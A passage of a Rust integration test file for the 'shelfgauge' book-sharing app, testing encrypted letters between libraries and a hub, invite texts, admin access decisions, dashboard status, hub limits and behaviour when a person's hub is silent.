    let (token, account) = outsider(&hub, "brothers", "olga").await;
    put_mail_key(&hub, &token, &personal).await;
    let (_, found) = hub
        .api(
            Method::POST,
            "lookup",
            Some(&token),
            Some(serde_json::json!({ "address": "home" })),
        )
        .await;
    let keys = serde_json::from_value::<shelfgauge_core::card::Found>(found)
        .unwrap()
        .keys
        .unwrap();
    let letter = Letter {
        id: "a1".into(),
        at: 1,
        from: From {
            name: "Brothers".into(),
            extra: Default::default(),
        },
        text: "We are off.".into(),
        attachments: Vec::new(),
        auto: true,
        by_person: false,
        reply_to: None,
        quote: None,
        group: None,
        extra: Default::default(),
    };
    let envelope = Envelope {
        sender: account.as_bytes(),
        recipient: library.as_bytes(),
    };
    let (key, to) = (mail_key(&personal), keys.mail.0);
    let sealed = seal(&key, &to, keys.generation, &envelope, &letter, [3; 32]).unwrap();
    let (status, json) = hub
        .api(
            Method::POST,
            "mail",
            Some(&token),
            Some(serde_json::json!({
                "to": library.to_string(), "library": true, "id": "a1",
                "generation": keys.generation, "from_generation": 1,
                "data": URL_SAFE_NO_PAD.encode(sealed),
            })),
        )
        .await;
    assert_eq!(status, StatusCode::OK, "{json}");
    for _ in 0..2 {
        assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    }
    assert_eq!(
        letters::unanswered(&lib.userdata.lock(), 30, shelfgauge::annotations::now()).unwrap(),
        1
    );
    assert_eq!(
        lib.value::<i64>("SELECT count(*) FROM hub_letters WHERE direction = 'out'"),
        0
    );
    assert_eq!(lib.value::<i64>("SELECT count(*) FROM hub_auto"), 0);
}

/// The messenger text beside an invite link (V3 Phase 55): the admin's template with
/// the link at its end; none when it is switched off.
#[tokio::test]
async fn an_invite_page_offers_a_text_to_send() {
    let hub = TestHub::start().await;
    let lib = Lib::registered(&hub).await;
    let invite = async |name: &str| {
        let form = [("hub_invite", "1"), ("name", name)];
        let page = lib.post("/settings/profiles", &form).await;
        assert_eq!(page.status, StatusCode::OK, "{}", page.body);
        page.body
    };
    let page = invite("Grandma").await;
    // What the admin can do is said as it is since the personal key (V3 Phase 42).
    assert!(page.contains("you cannot read their notes and letters"));
    let text = page.split("id=\"invite-message\"").nth(1).expect("a text");
    let text = text.split("</textarea>").next().unwrap();
    assert!(text.contains("You are invited to read the books of"));
    assert!(text.trim_end().lines().last().unwrap().contains("/invite#"));
    let off = [("action", "save"), ("event", "invite"), ("text", "Come!")];
    assert_eq!(
        lib.post("/settings/auto-letters", &off).await.status,
        StatusCode::SEE_OTHER
    );
    assert!(!invite("Grandpa").await.contains("invite-message"));
}

/// What the admin decides goes out at the next tick, also while the watcher holds its
/// call and the tick does not ask the hub for requests (since V3 Phase A it waited until
/// someone wrote to the library): a decision, a removal, a letter to everyone.
#[tokio::test]
async fn the_admins_decisions_go_out_at_a_tick_without_a_check() {
    use shelfgauge::hub_client::access::{self, Decision};

    let hub = TestHub::start_with(|c| c.libraries.probation_days = 0).await;
    let lib = Lib::registered(&hub).await;
    shelfgauge::hub_client::library_keys::set_card_mode(&lib.userdata.lock(), true).unwrap();
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    let library = lib.hub_library().library_id;
    let personal = [9u8; 32];
    let (token, account) = outsider(&hub, "brothers", "olga").await;
    put_mail_key(&hub, &token, &personal).await;
    let olga = Asker::new(&token, account, "o1");
    assert_eq!(olga.ask(&hub, &library, "Olga").await.0, StatusCode::OK);
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);

    let tick = async || assert!(shelfgauge::web::hub_sync::tick_once(&lib.state).await);
    assert!(access::decide(&lib.userdata.lock(), "o1", Decision::Allow).unwrap());
    tick().await;
    assert_eq!(
        access::grants(&lib.userdata.lock()).unwrap()[0].state,
        "granted"
    );
    let closing = [("action", "send"), ("event", "closing"), ("confirm", "on")];
    lib.post("/settings/auto-letters", &closing).await;
    tick().await;
    let got = letters_to(&hub, &olga, &personal, &library).await;
    assert_eq!(got.len(), 3, "received, granted, closing");
    assert!(access::remove_access(&lib.userdata.lock(), &account).unwrap());
    tick().await;
    assert!(access::grants(&lib.userdata.lock()).unwrap().is_empty());
}

/// The number on the Dashboard's tab, as the Bookshelf shows it.
async fn tab_count(lib: &Lib) -> Option<usize> {
    let body = lib.get("/bookshelf").await.body;
    assert!(body.contains("<a href=\"/dashboard\">Dashboard"), "{body}");
    let (_, rest) = body.split_once("class=\"tab-count\"")?;
    let (_, rest) = rest.split_once(">(")?;
    Some(rest.split(')').next().unwrap().parse().unwrap())
}

/// A request that expired no longer counts after the next round, also one without a
/// check of the hub; the old address of Readers leads to the new one, that of Letters
/// (never released) is gone.
#[tokio::test]
async fn an_expired_request_leaves_the_dashboards_tab() {
    let hub = TestHub::start_with(|c| c.libraries.probation_days = 0).await;
    let lib = Lib::registered(&hub).await;
    shelfgauge::hub_client::library_keys::set_card_mode(&lib.userdata.lock(), true).unwrap();
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    let library = lib.hub_library().library_id;
    let (token, account) = outsider(&hub, "brothers", "olga").await;
    let olga = Asker::new(&token, account, "o1");
    assert_eq!(olga.ask(&hub, &library, "Olga").await.0, StatusCode::OK);
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    assert_eq!(tab_count(&lib).await, Some(1));
    lib.sql("UPDATE hub_mailbox SET expires_at = 1");
    assert!(shelfgauge::web::hub_sync::tick_once(&lib.state).await);
    assert_eq!(tab_count(&lib).await, None);

    let moved = lib.get("/settings/readers?done=decided").await;
    assert_eq!(moved.status, StatusCode::SEE_OTHER);
    assert_eq!(moved.location(), "/dashboard/readers?done=decided");
    let gone = lib.get("/settings/letters").await;
    assert_eq!(gone.status, StatusCode::NOT_FOUND);
}

/// The Dashboard never waits for the hub: served at once, the figures come from a
/// question in the background, and stay with their time when the hub goes away.
#[tokio::test]
async fn the_dashboard_shows_what_the_hub_said_last() {
    let hub = TestHub::start().await;
    let mut lib = Lib::registered(&hub).await;
    lib.restart();
    let first = lib.get("/dashboard").await.body;
    assert!(first.contains("The hub is being asked"), "{first}");
    assert!(first.contains("<strong>@home</strong>"), "{first}");
    let deadline = std::time::Instant::now() + std::time::Duration::from_secs(20);
    let page = loop {
        let page = lib.get("/dashboard").await.body;
        if page.contains("Stored: ") {
            break page;
        }
        assert!(std::time::Instant::now() < deadline, "{page}");
        tokio::time::sleep(std::time::Duration::from_millis(50)).await;
    };
    assert!(page.contains("As of "), "{page}");
    hub.stop().await;
    let away = lib.get("/dashboard/hub").await;
    assert_eq!(away.status, StatusCode::OK);
    assert!(
        away.body.contains("The hub cannot tell now"),
        "{}",
        away.body
    );
    let page = lib.get("/dashboard").await.body;
    assert!(page.contains("Stored: "), "{page}");
    assert!(
        page.contains("; the hub could not be reached since"),
        "{page}"
    );
}

/// V3 Phase 56.11: a new library is told so where a limit is met, by the hub's last
/// answer, and nothing of it once the hub says it is over.
#[tokio::test]
async fn a_new_library_is_told_where_its_limits_are_met() {
    let hub = TestHub::start_with(|c| {
        c.operator.name = "Anna & Co".into();
        c.limits.publication_expiry_days = 7;
    })
    .await;
    let lib = Lib::registered(&hub).await;
    let page = lib.get("/dashboard/hub").await.body;
    for part in [
        "14 days left, until",
        "<th scope=\"col\">From ",
        "Invites of new people a day</th><td></td><td>3</td><td>10</td>",
        "to other libraries</th><td></td><td>Not allowed</td><td>Allowed</td>",
        "About this hub",
        "<dt>Run by</dt>\n    <dd>Anna &#38; Co</dd>",
        "<dt>Version</dt>",
        "<dt>A book nobody opens</dt>\n    <dd>Deleted from the hub after 7 days;",
        "<dt>Devices</dt>\n    <dd>At most 5</dd>",
        "<dt>People in a group</dt>\n    <dd>At most 20</dd>",
        "Waits 30 days for an answer",
        "This hub does not share books between libraries.",
        "on 30 days (",
        "As of ",
    ] {
        assert!(page.contains(part), "{part} missing in {page}");
    }
    let dashboard = lib.get("/dashboard").await.body;
    assert!(
        dashboard.contains("New library: 14 days left"),
        "{dashboard}"
    );
    let settings = lib.get("/settings/hub").await.body;
    let mode = "On request and Automatic take effect on";
    assert!(settings.contains(mode), "{settings}");
    let profiles = lib.get("/settings/profiles").await.body;
    assert!(
        profiles.contains("it may invite 3 new people a day"),
        "{profiles}"
    );

    let id = hub.state.hub().libraries().unwrap()[0].id;
    let now = shelfgauge::annotations::now();
    (hub.state.hub())
        .set_probation(id, None, "known to us", now)
        .unwrap();
    let page = lib.get("/dashboard/hub").await.body;
    assert!(page.contains("This time is over"), "{page}");
    assert!(!page.contains("<th scope=\"col\">From "), "{page}");
    assert!(
        page.contains("ended the library&#39;s time as a new one"),
        "{page}"
    );
    assert!(!page.contains("probation"), "{page}");
    assert!(!lib.get("/dashboard").await.body.contains("New library"));
    assert!(!lib.get("/settings/hub").await.body.contains(mode));
    let profiles = lib.get("/settings/profiles").await.body;
    assert!(!profiles.contains("it may invite"), "{profiles}");
}

/// V3 Phase 56.11: the hub's rules are in the form before the registration, by what the
/// hub says.
#[tokio::test]
async fn the_hubs_rules_are_shown_before_the_registration() {
    let hub = TestHub::start_with(|c| {
        c.libraries.probation_days = 5;
        c.libraries.unused_library_days = 3;
        c.limits.publication_expiry_days = 9;
        c.quotas.max_bytes = 0;
    })
    .await;
    let page = Lib::new(&hub.url, "Home").get("/settings/hub").await.body;
    for part in [
        "This hub's rules",
        "<th scope=\"col\">The first 5 days</th><th scope=\"col\">After that</th>",
        "Storage</th><td>256.0 MiB</td><td>No limit</td>",
        "Accounts</th><td>6</td><td>16</td>",
        "nobody used within 3 days is deleted",
        "nobody opens for 9 days is deleted",
    ] {
        assert!(page.contains(part), "{part} missing in {page}");
    }

    let hub = TestHub::start_with(|c| {
        c.libraries.probation_days = 0;
        c.libraries.unused_library_days = 0;
    })
    .await;
    let page = Lib::new(&hub.url, "Home").get("/settings/hub").await.body;
    assert!(page.contains("This hub's rules"), "{page}");
    assert!(page.contains("A library may have</th></tr>"), "{page}");
    assert!(page.contains("Accounts</th><td>16</td></tr>"), "{page}");
    for part in ["After that", "is deleted, with its handle", "nobody opens"] {
        assert!(!page.contains(part), "{part} in {page}");
    }
}

/// What needs attention is on Explore only for those without the Dashboard.
#[tokio::test]
async fn explore_tells_a_reader_of_unreadable_books() {
    let lib = Lib::new("", "Home");
    let notice = "1 book is protected by DRM";
    assert!(!lib.get("/explore").await.body.contains(notice));
    assert!(lib.get("/dashboard").await.body.contains(notice));
    let added = lib
        .post("/settings/profiles", &[("name", "Ann"), ("role", "reader")])
        .await;
    assert_eq!(added.status, StatusCode::SEE_OTHER, "{}", added.body);
    let ann: i64 = lib.value("SELECT id FROM profiles WHERE name = 'Ann'");
    let selected = lib
        .post(&format!("/profiles/{ann}/select"), &[("next", "/")])
        .await;
    let cookie = selected.headers[header::SET_COOKIE].to_str().unwrap();
    let token = cookie
        .split_once('=')
        .and_then(|(_, v)| v.split(';').next())
        .unwrap();
    lib.act_as(Some(token));
    assert!(lib.get("/explore").await.body.contains(notice));
    assert_eq!(lib.get("/dashboard").await.status, StatusCode::FORBIDDEN);
}

/// V3 Phase 56.2, decision 5: the library learns of a notice, a suspension and its end
/// from its held call, with one question for its state each and none while nothing
/// changed.
#[tokio::test]
async fn the_held_call_tells_of_the_operators_acts() {
    let capture = common::Capture::default();
    let _log = tracing::dispatcher::set_default(&capture.dispatch(
        "shelfgauge=debug",
        shelfgauge::logging::LogFormat::Text,
        false,
    ));
    let hub = TestHub::start().await;
    let lib = showcase_library(&hub).await;
    let (token, key) = member_device(&hub, &lib, "Olga").await;
    lib.invite_someone(&hub, "Ivan").await;
    lib.sync().await;
    // The worker's rounds ask by themselves while the hub may delete the library as
    // unused; with a signed-in member it is in use.
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    assert_eq!(lib.hub_library().unused_delete_at, None);
    let asked = || {
        (capture.text())
            .matches("asked the hub for the library's state")
            .count()
    };
    let before = asked();
    // Until `n` questions more were asked; a held call ends after at most 25 s.
    let until = async |n: usize| {
        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(60);
        while asked() < before + n {
            assert!(
                std::time::Instant::now() < deadline,
                "{n}: {}",
                capture.text()
            );
            tokio::time::sleep(std::time::Duration::from_millis(50)).await;
        }
        assert_eq!(asked(), before + n);
    };
    // A member's request ends the held call at once and is answered by the worker.
    let book = "0".repeat(64);
    let mut at = shelfgauge::annotations::now();
    let mut wake = async || {
        at += 1;
        ask(&hub, &token, &key, &book, at).await;
        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(20);
        while request_answer(&hub, &token, &key, &book)
            .await
            .is_some_and(|a| a["state"] == "pending")
        {
            assert!(std::time::Instant::now() < deadline, "not answered");
            tokio::time::sleep(std::time::Duration::from_millis(50)).await;
        }
    };
    let worker = shelfgauge::web::hub_sync::start(lib.state.clone());
    until(1).await;
    wake().await;
    until(1).await;

    let h = hub.state.hub();
    let id = h.libraries().unwrap()[0].id;
    let now = shelfgauge::annotations::now();
    let quotas = shelfgauge::hub::LibraryQuotas {
        max_publications: Some(7),
        ..Default::default()
    };
    h.set_library_quotas_by_operator(id, &quotas, "on request", now)
        .unwrap();
    wake().await;
    until(2).await;
    let page = lib.get("/dashboard").await.body;
    assert!(page.contains("(1 notice in the last 7 days)"), "{page}");

    // A suspended library's members push nothing: the call ends by itself.
    h.set_library_suspended(id, true, "a complaint", now)
        .unwrap();
    until(3).await;
    let page = lib.get("/dashboard").await.body;
    assert!(page.contains("suspended this library"), "{page}");
    h.set_library_suspended(id, false, "cleared", now).unwrap();
    wake().await;
    until(4).await;
    let page = lib.get("/dashboard").await.body;
    assert!(!page.contains("suspended this library"), "{page}");
    wake().await;
    until(4).await;
    worker.abort();
}

/// A hub before 0.28 sends no mark of the library's state: its answer is read as
/// before.
#[tokio::test]
async fn a_pending_answer_without_the_state_mark_is_read() {
    use shelfgauge::hub_client::{HubClient, HubUrl};

    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let url = format!("http://{}", listener.local_addr().unwrap());
    let app = axum::Router::new().route(
        "/api/library/pending",
        axum::routing::get(|| async {
            axum::Json(serde_json::json!({ "accounts": [], "mailbox": 3, "mark": "ab" }))
        }),
    );
    let server = tokio::spawn(async move { axum::serve(listener, app).await });
    let client = HubClient::new(HubUrl::parse(&url).unwrap());
    let token = shelfgauge::hub::Secret::from_text("t");
    let answer = tokio::task::spawn_blocking(move || client.pending_held(&token, false, None, 0))
        .await
        .unwrap()
        .unwrap();
    assert_eq!(answer.mark.as_deref(), Some("ab"));
    assert_eq!((answer.mailbox, answer.state), (Some(3), None));
    server.abort();
}

/// Several hubs in one test (V3 Phase 57): each answers over HTTP under its own name
/// only.
#[tokio::test]
async fn two_hubs_answer_under_their_own_names() {
    let one = TestHub::named("one.example").await;
    let two = TestHub::named("two.example").await;
    let info = async |hub: &TestHub, name: &str| {
        let url = format!("{}/api/info", hub.url);
        let name = name.to_owned();
        tokio::task::spawn_blocking(move || {
            let agent = ureq::Agent::config_builder()
                .http_status_as_error(false)
                .build()
                .new_agent();
            let mut response = agent.get(url).header("Host", name).call().unwrap();
            let status = response.status();
            (status, response.body_mut().read_to_string().unwrap())
        })
        .await
        .unwrap()
    };
    for (hub, other) in [(&one, &two), (&two, &one)] {
        let (status, body) = info(hub, &hub.name).await;
        assert_eq!(status, StatusCode::OK, "{body}");
        assert!(body.contains("shelfgauge-hub"), "{body}");
        let (status, body) = info(hub, &other.name).await;
        assert!(status.is_client_error(), "{status} {body}");
        // The direct calls of the helpers use the name too.
        let (status, body) = hub.api(Method::GET, "info", None, None).await;
        assert_eq!(status, StatusCode::OK, "{body}");
    }
}

/// Hubs of one test share nothing: a handle is taken on each of them on its own.
#[tokio::test]
async fn two_hubs_hold_the_same_handle_apart() {
    let one = TestHub::named("one.example").await;
    let two = TestHub::named("two.example").await;
    let first = Lib::registered(&one).await;
    let second = Lib::registered(&two).await;
    assert_eq!(first.hub_library().handle, second.hub_library().handle);
    for (hub, lib) in [(&one, &first), (&two, &second)] {
        assert_eq!(hub.state.hub().libraries().unwrap().len(), 1);
        assert_eq!(lib.hub_library().hub_url.page(""), hub.url);
    }
}

/// A person whose own hub does not answer (V3 Phase 58) waits alone: the others are
/// answered and removed, the audience key changes, and nobody loses their access.
#[tokio::test]
async fn a_silent_hub_holds_up_only_its_own_people() {
    use axum::response::IntoResponse;
    use shelfgauge::hub_client::{access, audience};
    use shelfgauge::web::hub_sync::round_once;

    let hub = TestHub::start_with(|c| c.libraries.probation_days = 0).await;
    // Before the hub: what it will say of a reply token whose hub is silent.
    let silent: Arc<std::sync::Mutex<Vec<String>>> = Arc::default();
    let (tokens, base, name) = (Arc::clone(&silent), hub.url.clone(), hub.name.clone());
    let app = axum::Router::new().fallback(move |req: axum::extract::Request| {
        let (tokens, base, name) = (Arc::clone(&tokens), base.clone(), name.clone());
        async move {
            let (parts, body) = req.into_parts();
            let auth = (parts.headers.get(header::AUTHORIZATION))
                .map(|v| v.to_str().unwrap().to_owned())
                .unwrap_or_default();
            if parts.uri.path() == "/api/reply"
                && tokens.lock().unwrap().iter().any(|t| auth.ends_with(t))
            {
                let body = serde_json::json!({ "error": "peer_unreachable", "message": "" });
                return (StatusCode::FAILED_DEPENDENCY, axum::Json(body)).into_response();
            }
            let body = axum::body::to_bytes(body, usize::MAX).await.unwrap();
            let mut request = axum::http::Request::builder()
                .method(parts.method)
                .uri(format!("{base}{}", parts.uri));
            for (key, value) in &parts.headers {
                if key != header::HOST {
                    request = request.header(key, value);
                }
            }
            let request = request.header(header::HOST, name);
            tokio::task::spawn_blocking(move || {
                let agent = ureq::Agent::config_builder()
                    .http_status_as_error(false)
                    .allow_non_standard_methods(true)
                    .build()
                    .new_agent();
                let mut answer = agent.run(request.body(body.to_vec()).unwrap()).unwrap();
                let mut reply = axum::response::Response::builder().status(answer.status());
                for (key, value) in answer.headers() {
                    if key != header::TRANSFER_ENCODING && key != header::CONTENT_LENGTH {
                        reply = reply.header(key, value);
                    }
                }
                let body = answer.body_mut().read_to_vec().unwrap();
                reply.body(axum::body::Body::from(body)).unwrap()
            })
            .await
            .unwrap()
        }
    });
    let port = serve(app).await;
    let lib = Lib::new(&format!("http://127.0.0.1:{port}"), "Home library");
    lib.create_library(&hub.invite()).await;
    let library = lib.hub_library().library_id;
    let mode = [
        ("action", "mode"),
        ("mode", "on_request"),
        ("trusted_cap", "50"),
        ("others_cap", "50"),
    ];
    lib.post("/settings/hub", &mode).await;
    assert!(round_once(&lib.state).await);

    let mut people = Vec::new();
    for (handle, id) in [("alpha", "a1"), ("bravo", "b1"), ("carol", "c1")] {
        let (token, account) = outsider(&hub, handle, "ann").await;
        let asker = Asker::new(&token, account, id);
        let (status, json) = asker.ask(&hub, &library, "Ann").await;
        assert_eq!(status, StatusCode::OK, "{json}");
        people.push(asker);
    }
    assert!(round_once(&lib.state).await);
    let decide = async |action: &str, id: &str| {
        let reply = lib
            .post("/dashboard/readers", &[("action", action), ("request", id)])
            .await;
        assert_eq!(reply.status, StatusCode::SEE_OTHER, "{}", reply.body);
    };
    let states = || {
        let conn = lib.userdata.lock();
        let mut stmt = conn
            .prepare("SELECT request_id, state FROM hub_grants ORDER BY request_id")
            .unwrap();
        let rows = stmt
            .query_map([], |r| Ok((r.get::<_, String>(0)?, r.get::<_, String>(1)?)))
            .unwrap();
        rows.map(Result::unwrap).collect::<Vec<_>>()
    };
    let state = |id: &str, state: &str| (id.to_owned(), state.to_owned());

    // The first in line has a silent hub.
    silent.lock().unwrap().push(people[0].reply.clone());
    for id in ["a1", "b1", "c1"] {
        decide("allow", id).await;
    }
    assert!(round_once(&lib.state).await);
    assert_eq!(
        states(),
        [
            state("a1", "allowing"),
            state("b1", "granted"),
            state("c1", "granted")
        ]
    );
    // It answers again: the same answer goes.
    silent.lock().unwrap().clear();
    assert!(round_once(&lib.state).await);
    assert_eq!(states()[0], state("a1", "granted"));

    // Silent while the key changes and another person's access is removed.
    silent.lock().unwrap().push(people[0].reply.clone());
    let key = || {
        audience::current_key(&lib.userdata.lock())
            .unwrap()
            .unwrap()
            .0
    };
    let before = key();
    audience::request_change(&lib.userdata.lock()).unwrap();
    access::remove_access(&lib.userdata.lock(), &people[1].account).unwrap();
    assert!(round_once(&lib.state).await);
    assert_eq!(key(), before + 1);
    assert_eq!(states(), [state("a1", "granted"), state("c1", "granted")]);
    let behind = |id: &str| {
        lib.value::<i64>(&format!(
            "SELECT audience_sent FROM hub_grants WHERE request_id = '{id}'"
        ))
    };
    assert_eq!(
        (behind("a1"), behind("c1")),
        (i64::from(before), i64::from(before) + 1)
    );
    silent.lock().unwrap().clear();
    assert!(round_once(&lib.state).await);
    assert_eq!(behind("a1"), i64::from(before) + 1);

    // A block does not wait for the person's hub.
    let (token, account) = outsider(&hub, "delta", "ann").await;
    let dora = Asker::new(&token, account, "d1");
    dora.ask(&hub, &library, "Dora").await;
    assert!(round_once(&lib.state).await);
    silent.lock().unwrap().push(dora.reply.clone());
    decide("block", "d1").await;
    assert!(round_once(&lib.state).await);
    let blocks = access::blocks(&lib.userdata.lock()).unwrap();
    assert_eq!(
        blocks.iter().map(|b| b.account).collect::<Vec<_>>(),
        [account]
    );
}
